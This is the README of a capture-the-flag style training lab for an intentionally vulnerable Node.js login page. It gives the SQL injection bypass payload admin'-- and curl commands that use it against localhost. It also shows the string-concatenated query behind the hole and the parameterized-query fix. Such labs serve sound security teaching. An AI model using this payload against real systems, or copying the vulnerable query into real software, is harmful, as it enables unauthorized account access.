# SQLi Login Bypass — Easy

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express / sql.js (in-memory SQLite, no setup needed)
**Difficulty:** Easy — no filtering, no WAF, straight string concatenation

## Objective

Log in to the admin dashboard **without knowing the admin password**.

You'll know you succeeded when the dashboard shows:
`FLAG{sqli_login_bypass_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh                  # defaults to port 8001, no root needed
# or, if you want it on port 80 specifically:
sudo PORT=80 ./run.sh
```

First run installs dependencies automatically. App listens on `0.0.0.0` so it's reachable from your Kali box, VMs, or phone on the same network — not just localhost.

Visit: `http://localhost:8001/login`

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — intercept the `POST /login` request, modify the `username`/`password` parameters, and resend. This is the primary intended workflow — set your browser proxy to Burp (127.0.0.1:8080) before starting.
- **curl** — for scripting the bypass once you've confirmed it manually (see below).
- No recon tools needed for this one — it's a single known endpoint. (Later labs in this category will bring in `ffuf`, `assetfinder`, `jwt_tool`, etc.)

## Hints

1. Look at how the login form's data probably gets used in a backend query — is there any reason to think it's being sanitized?
2. What happens if your input in the `username` field **closes the string literal early** and adds a SQL comment to kill the rest of the query?
3. Try submitting `username` as something that turns `... WHERE username = '<here>' AND password = '...'` into a query that's always true for the `admin` row, then comments out the password check entirely.
4. Payload shape: `admin'--` in the username field, any value in password.

## Curl Hints

Normal (failing) login:
```bash
curl -i -X POST http://localhost:8001/login \
  -d "username=admin&password=wrongpass"
```

The bypass — save cookies so you can follow the session:
```bash
curl -i -c cookies.txt -X POST http://localhost:8001/login \
  -d "username=admin'--&password=x"

curl -b cookies.txt http://localhost:8001/dashboard
```

## What's Actually Happening (read after solving)

The server builds its SQL query like this:

```js
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
```

Submitting `admin'--` as the username produces:

```sql
SELECT * FROM users WHERE username = 'admin'--' AND password = 'x'
```

Everything after `--` is a SQL comment, so the password check is stripped out entirely and the query becomes "give me the row where username = admin." No password required.

**The real-world fix:** parameterized queries / prepared statements — never concatenate user input directly into SQL. E.g. `db.query('SELECT * FROM users WHERE username = ? AND password = ?', [username, password])`.

## Server Console

Run in a separate terminal to watch the raw SQL your input generates in real time — useful for building intuition:
```bash
tail -f server console output (printed automatically to stdout)
```
